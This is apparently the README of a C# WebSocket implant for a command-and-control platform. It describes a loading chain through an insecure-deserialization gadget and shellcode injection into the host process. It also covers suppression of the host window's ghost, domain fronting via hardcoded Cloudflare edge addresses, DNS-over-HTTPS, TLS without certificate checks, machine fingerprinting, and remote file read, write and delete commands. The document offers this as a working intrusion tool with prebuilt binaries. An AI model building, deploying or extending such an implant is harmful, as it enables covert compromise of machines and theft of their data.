# csharp-agent

The C# **WebSocket** agent for the [C2](https://github.com/nostdlib) platform — the successor of
`CSharpShellcodeInjector`. It is a .NET Framework **2.0** class library (single `System` reference,
no LINQ, no unsafe code) whose COM-visible entry (`Program`, fired from its static constructor)
loads via the C2's insecure-deserialization chain, then turns the host process into an implant
that speaks the C2's WebSocket leg over a network stack of its own — raw sockets, and TLS 1.3
for the encrypted listener.

The infection chain it sits in:

```
JScript stager → (0x0B UpgradeNetFramework, deserialization) → csharp-agent → (0x0C UpgradeNative, injection) → PIC WebSocket agent
```

## Environment contract

The agent carries **no baked configuration**; the process environment the host left behind picks
the mode:

| Variable | Meaning |
|---|---|
| `H_URL` | The listener the agent dials — `ws://` or `wss://`, bare origin or with a path. Set ⇒ agent mode: the session loop parks the loading thread (see Host contract). Any other scheme makes the agent return at once. |

The name is the JScript breed's, where the same variable carries an HTTP beacon root; for this
breed the value is a WebSocket listener and nothing else.

`W_URL` (the listener the injected WebSocket agent connects to) is read by the INJECTED agent
from the process environment — the `0x0C` payload's trailing env lines set it. The `0x0C` PIC
bytes ride the command itself (`[binLen:u32le][bytes][env lines]`): there is NO runtime
download and NO `A_URL` anywhere in this agent (the C2 fetches the bytes browser-side and
embeds them).

## Identity

Identity is the HTTP header set on the opening handshake of every dial — the panel reads it
there and from no frame. The contract is the one every breed ships, so an upgrade takeover
keeps ONE agent row:

- **`X-Api-Version`** is `1`, **`X-Platform`** `Windows`, **`X-Client-Id`** `2` (this breed; the
  JScript agent is `1`).
- **`X-Client-Features`** is always `1200000000000000`: **FileSystem** (category 1) and
  **UpgradeNative** (category 4). Nothing else is offered — no shell, no display.
- **`X-Device-Id`** derives the canonical per-machine value (docs/11 §4.3 — one chain every
  breed shares, so one machine is one agent row): the **SMBIOS type-1 UUID** first
  (byte-identical to `Win32_ComputerSystemProduct.UUID`, all-0x00/all-0xFF rejected), falling
  back to the `MachineGuid` from the **64-bit registry view** (`RRF_SUBKEY_WOW6464KEY` — the
  view Windows setup wrote; Wow6432Node carries no MachineGuid on stock x64, so a 32-bit-view
  read silently fails), omitted when neither resolves — never a placeholder. The assembly's
  OWN host bitness never picks the view.
- **`X-Session-Id`** is a random per-PROCESS GUID: NOT identity — rows stay keyed by the machine
  uuid — but a fresh value each launch lets the operator tell concurrent or succeeding runtimes
  on one machine apart, and makes a hand-over to this breed visible.
- `X-Device-Name`, `X-User-Id`, `X-Device-Arch`, `X-App-Arch`, `X-OS-Version` and `X-OS-Build`
  are optional: each is omitted when it was not detected, or when its value carries a control
  character (below 0x20 other than tab, or 0x7F) — the agent's own HTTP stack's header-value
  rule. Non-ASCII rides as UTF-8: a Cyrillic user or computer name reaches the C2 verbatim.
  "Not reported" beats a mangled name; the row stays keyed by `X-Device-Id`.

## Host contract

- **Agent mode is a blocking takeover.** `Beacon.Run` runs ON the thread that deserialized the
  assembly and parks it in the session loop. The JScript agent whose `0x0B` UpgradeNetFramework
  loaded us stays parked inside its dispatch — so exactly ONE agent answers for the shared
  machine.
- **`Run` returns only when a dial fails.** The session loop has no exit of its own: a session
  that ends is followed by a new dial. A dial is ONE pass under its clock (see Dialing); when
  that pass fails, `Run` returns and the deserialization unwinds back into the script host's
  dispatch — the JScript agent underneath resumes its own loop. The panel infers how the
  hand-over ended from what follows; this agent owes the `0x0B` command no reply and sends
  none: every frame it writes answers a command.
- **The host's window is not ghosted.** `Run` alone leaves the host window still answering (the
  CLR's wait on that apartment thread takes a sent message); `UpgradeNative` is what stops the
  pump for good, because the PIC agent's loop runs natively on the same thread. Windows answers
  a window whose thread stopped pumping with a *ghost* — `dwm.exe`'s own copy of the window, and
  an UNOWNED one, so it owns a taskbar button however well the original was hidden (mshta's host
  master parks the window off-screen and takes it out of the taskbar). So right before the
  session loop parks the thread the agent calls `user32!DisableProcessWindowsGhosting` for the
  whole process (`HostWindow`): no ghost, no button, through the native inject too.
- **The injected agent rides the same process.** `UpgradeNative` injects the delivered PIC
  (embedded in the command) into the current process; the agent therefore STAYS resident
  afterwards (exiting would kill the injected agent). `Exit` (`0x0A`) is the explicit operator
  terminate: it kills the host process and everything in it.

## Session

The dial is an HTTP/1.1 upgrade carrying the identity headers; a `101` opens the session, which
is then a receive loop:

- **A command is one binary message** `[opcode:u8][corrId:u32le][payload]`. **Its reply is one
  binary message** `[status:u32le][corrId:u32le][body]` — the correlation id is echoed, the
  status is 0 for done, 1 for failed, 2 for a command this breed does not run.
- **Control frames are handled inside the read:** a ping is answered with its pong, a close
  frame with a close frame (and the session ends); text frames are skipped and a fragmented
  message is assembled into the one it is. No message above 4 MiB is accepted.
- **An idle session stays up.** A receive waits 60 s at a time and one that hears nothing simply
  waits again — the panel's keep-alive pings arrive there and are answered.
- **A reply is written whole within 30 s**, or the session is down.
- **A session that ends** (a read or a reply failed, a close frame, an empty message) is closed
  and followed by a new dial with a fresh identity block. There is no retry inside a dial.

## Dialing

How the host of `H_URL` is reached depends on what it is:

| The host | How it is dialed |
|---|---|
| an address literal (`ws://10.0.0.5:5001`) | directly — no edge address, no resolver |
| `localhost`, `*.localhost` | directly, to the loopback address |
| a NAME | the edge addresses first, the resolver only after none of them serves it |

**The edge addresses** are five Cloudflare ones baked into the agent — the same list, in the
same order, as the PIC agent and the PowerShell agent (`src/lib/network/websocket/dial_plan.h`
of the PIC agent is the one source):

```
172.66.147.243   104.16.6.189   162.159.137.1   188.114.96.1   108.162.192.1
```

Each is dialed on the URL's port with the NAME as SNI and as `Host`: the front sees the hostname
it would have seen on a resolved dial, and the dial needs no DNS lookup to reach a listener
behind that front.

**What the agent remembers between its dials:**

- the edge address that carried a session goes FIRST on the next dial (until it fails);
- a NAME that every edge answered without the upgrade is resolved without the edges being tried
  again.

**One pass under one clock of 90 s.** The remembered edge, the remaining edges in order, the
resolver, the resolved address — then the dial is over, whatever is left of the clock.

| Attempt | Connect | Answer |
|---|---|---|
| an edge address | 3 s | 10 s |
| a DoH server | 5 s | 10 s |
| the resolved address | 5 s | 15 s |

Each wait is cut to what the clock leaves; a clock with nothing left ends the dial as a
`Timeout` before anything more is sent.

**What counts as an answer.** An address that gives a COMPLETE reply that is not the upgrade —
a 404 from a panel that ignores the machine, an error page, a captive portal — refused the dial,
and the next address is tried. A failed attempt (no connect in time, no reply in time, a broken
handshake) is no answer at all: it never marks a name as unserved.

**The resolver speaks DoH only** — DNS over HTTPS to `1.1.1.1`, `1.0.0.1` (`one.one.one.one`),
`8.8.8.8`, `8.8.4.4` (`dns.google`), each over the TLS client below — and asks for A records.

## Transport

Nothing of `System.Net` is used: the socket layer opens AFD endpoints through ntdll.

- **`ws://`** runs over a socket channel with a reader thread of its own: a receive that waits
  and hears nothing leaves the socket alone.
- **`wss://`** runs over the agent's own TLS 1.3 client. One cipher suite
  (`TLS_CHACHA20_POLY1305_SHA256`); key shares for `secp256r1` and `secp384r1` are offered up
  front, so no HelloRetryRequest is needed; the listener's NAME rides as SNI. **The server's
  certificate is not validated** — the chain is carried in the handshake and not checked.
- **The client expects the server's flight in one order**, the one TLS 1.3's middlebox
  compatibility mode produces: ServerHello, ChangeCipherSpec, EncryptedExtensions, Certificate,
  CertificateVerify, Finished. Cloudflare's edge answers that way. A server that omits the
  ChangeCipherSpec record, negotiates another version or offers none of the suite is refused,
  and the attempt fails.
- **While dialing**, the connect and every read are bounded by the dial's waits above. **An
  established session** keeps the socket layer's own defaults: five minutes per read.

## Commands

| Opcode | Command | Behavior |
|---|---|---|
| `0x05` | ListDirectory | `[path UTF-16LE + NUL][block]`; an empty path lists the drives. The block is the panel's paging: OPEN `[1][maxEntries u32]`, NEXT `[2][cursor u64]`, CLOSE `[3][cursor u64]`. The body of a reply: a directory that fits one page is `[count u32][format u32 = 3][entries]`; a larger one arrives page by page, `[count][format 4][cursor u64][flags u32][entries]` (flags bit 0 = more follow), each page cut at the entry count asked for — never above 65536 —, 1 MiB of entries or 5 s of reading, and every NEXT hands the cursor back. At most four listings are open at once (the one read longest ago gives up its slot); CLOSE answers the bare status word, a listing closes with its last page, and a session that ends closes them all. A failure is status `1` with a cause in the body: 67 access denied, 68 path not found, 69 device gone, 59 path too long, 66 malformed command. |
| `0x06` | ReadFile | `[count u64][offset u64][path]`. Status 0 with the body `[bytesRead u64][data]`; at most 16 MiB a command. |
| `0x07` | HashFile | `[count u64][offset u64][path]`. Status 0 with the body `[SHA-256 32 bytes]` of `count` bytes from `offset` — the whole file when count is 0. |
| `0x0D` | WriteFile | `[size u64][offset u64][mode u8][path][data]` — one chunk of an upload, the same wire as the PIC agent's. `mode` carries the open flags Write `0x02`, Append `0x04`, Create `0x08`, Truncate `0x10` (every other bit is dropped); the file is opened per chunk, put at the absolute `offset` unless appending, and a chunk of no data is how an empty file is made. Status 0 with the body `[bytesWritten u64]`. A failure is status `1` with a cause in the body: 66 malformed (a mode without Write or Append, a truncate without Write, with Append or at a non-zero offset, a size that differs from the data present or is above 16 MiB, an empty or unterminated path), 59 path too long, 50 open failed, 57 the offset could not be set, 53 write failed, 67 access denied, 68 path not found, 69 device gone. |
| `0x0E` | CreateDirectory | `[path]`. The one directory named — a missing parent is not made; one already there is a success. Status `0`, or `1` with 66 malformed, 59 path too long, 54 not created, 67, 68, 69. |
| `0x0F` | DeleteDirectory | `[path][flags u8]`; flags bit 0 takes the whole tree, otherwise only an empty directory goes. A filesystem root, a drive-relative path and any path with a `.`/`..` component are refused whole (66). Links are removed as links; a tree is walked 16 levels down. Status 0 with `[entriesDeleted u32][failedEntries u32]`; when the root is left standing, status `1` with `[cause][entriesDeleted][failedEntries]` — 88 not empty, 55 not removed, 59, 66, 67, 68, 69. |
| `0x10` | DeleteFile | `[path]`. A link goes as the link; a read-only file is refused, its attribute untouched. Status `0`, or `1` with 89 the path is a directory, 51 not deleted, 59, 66, 67, 68, 69. |
| `0x0A` | Exit | Kills the host process (and any agent injected into it). No reply. |
| `0x0B` | UpgradeNetFramework | Status `2`: the deserialization upgrade is the JScript agent's, this breed is already loaded. |
| `0x0C` | UpgradeNative | Payload after the opcode: `[binLen:u32le][PIC binary][NAME=value env lines]`. The PIC bytes ride the command; `W_URL` (the listener the injected WebSocket agent reads from the process env) is the only current env line. Status `0` = injected (the agent stays resident), `1` = failed or nothing to inject. |
| other | unknown | Status `2`. |

## Diagnostics

The **plain assets print nothing**: their log switch is off, though the text of most lines is
still in the image. The **debug-flavored builds** write one line per step to the process's
standard output — run the debug `.exe` from a shell and the lines land there; loaded as the
`0x0B` DLL, the log goes to whatever standard output the host has. The vocabulary:

`[1]–[7]` the lifecycle up to the first reply; `[dial]` one line per address an attempt was made
to — *took the dial*, *answered without the upgrade*, or *fell short of an answer* — and the
step to the resolver; `[cmd] 0x…` a delivered command; `[0x0C]` the inject steps; `[fs]` a
refused or failed filesystem command; `[exit] …` every fatal branch. The debug builds carry the
socket and TLS layers' own lines too. Ship debug builds only to a box you are debugging by hand.

## Build

Old-style csproj targeting .NET Framework 2.0 (compilable by any VS 2017+ / Build Tools msbuild):

```
msbuild csharp-agent.csproj /p:Configuration=Release
```

The post-build step emits `bin/Release/csharp-agent.b64.txt` (base64 of the DLL) for ad-hoc
testing of the deserialization chain.

## Tests

`tests/` holds the agent's tests: a console runner with the agent's own sources compiled in —
its compile list is read from `csharp-agent.csproj` at build time, so the tests exercise what
the shipped images are built from and nothing test-related ships in the agent's DLL. None of
them opens a socket.

- **The listing tests** create directories and read them back through a transliteration of the
  panel's own parser: the request block, an entry's wire bytes, whole listings, pages, the
  cursor table and the page limits.
- **The write tests** (`FsWriteTests`) drive `0x0D`–`0x10` through the dispatch: the request
  shapes refused with 66/59, the roots a recursive remove refuses, and against directories the
  tests build, what each command leaves behind — chunked and empty writes, truncate and append,
  single-level creates, empty-only and tree removal, a junction removed as the link.
- **The dial tests** run the dial sequence against recording stand-ins for the connector and
  the resolver: the order of the attempts, the remembered edge, the skipped edges, what is and
  is not an answer, and the clock cutting between attempts and inside each one.
- **The TLS buffer tests** cover the TLS layer's one buffer type: a fresh or cleared buffer
  taking its first bytes, growth carrying the live bytes and leaving the consumed ones behind.

```
msbuild tests/csharp-agent.tests.csproj /p:Configuration=Release /p:Platform=x64 /p:TargetFrameworkVersion=v4.0
tests\bin\x64\Release\csharp-agent-tests.exe
```

`-p:TargetFrameworkVersion=v2.0` runs the same tests on the .NET Framework 2.0 runtime
(`-p:Platform=x86` for the 32-bit one); the runner prints the CLR it actually ran on. The
tests build like the agent: where the targeting packs for v2.0 / v4.0 are missing, pass the
reference-assembly packages the way `.github/workflows/build.yml` does (`nuget install
Microsoft.NetFramework.ReferenceAssemblies.net20` / `.net40`, then
`-p:CustomAfterMicrosoftCommonTargets=<package>\build\*.targets`). CI builds and runs both
sides on x86 and x64 after the images.

## Releases

CI builds **one image per (arch × CLR side)** and publishes the binaries — the C2 consumes the
**binaries**, not the source: its Agents-table **CSharp-Agent** rows (one per arch ×
framework tag) point at the rolling release assets
`releases/download/release/csharp-agent-<net2|net4>-<i386|x86_64|aarch64>.dll`, fetched via
the relay `/proxy` or directly, parsed with dnlib (entry detection + identifier
obfuscation) and embedded into the deserialization blob. The Exploit window picks the row at
send time: the gadget's framework tag (the target's OS — Windows 7 takes CLR 2, the rest CLR 4)
and the target's host process arch. Every push to `main` recreates the rolling releases
(`build.yml`): **`release`** carries the plain assets, **`debug`** the debug-flavored
builds under the same names — the tag is the flavor (neither is a prerelease; the
plain `release` is pinned **Latest** so the panel's "latest release" listing and its
asset pickers stay on the plain flavor);
pushing a `v*` tag publishes a stable release (`release.yml`).

Each side × arch also ships a **self-running `.exe` sibling**
(`csharp-agent-<net2|net4>-<i386|x86_64|aarch64>.exe`): the same image compiled with
`OutputType=exe`, so the runtime entry point and the deserialization static ctor share one
guarded `Main` — run it directly with `H_URL` in the environment (e.g.
`set H_URL=wss://<listener>/ && csharp-agent-net2-i386.exe`) to isolate the transport
from the delivery chain. The panel never fetches these; its rows name the `.dll` assets.

**Debug vs release:** the assets the C2 panel fetches (the plain names on the rolling
**`release`** tag) and the debug-flavored builds (same names, on the rolling **`debug`** tag)
differ in one thing: the log. See Diagnostics.

## License

MIT — see [LICENSE](LICENSE). Usage is governed by [RESPONSIBLE_USE.md](RESPONSIBLE_USE.md) and
[SECURITY.md](SECURITY.md).
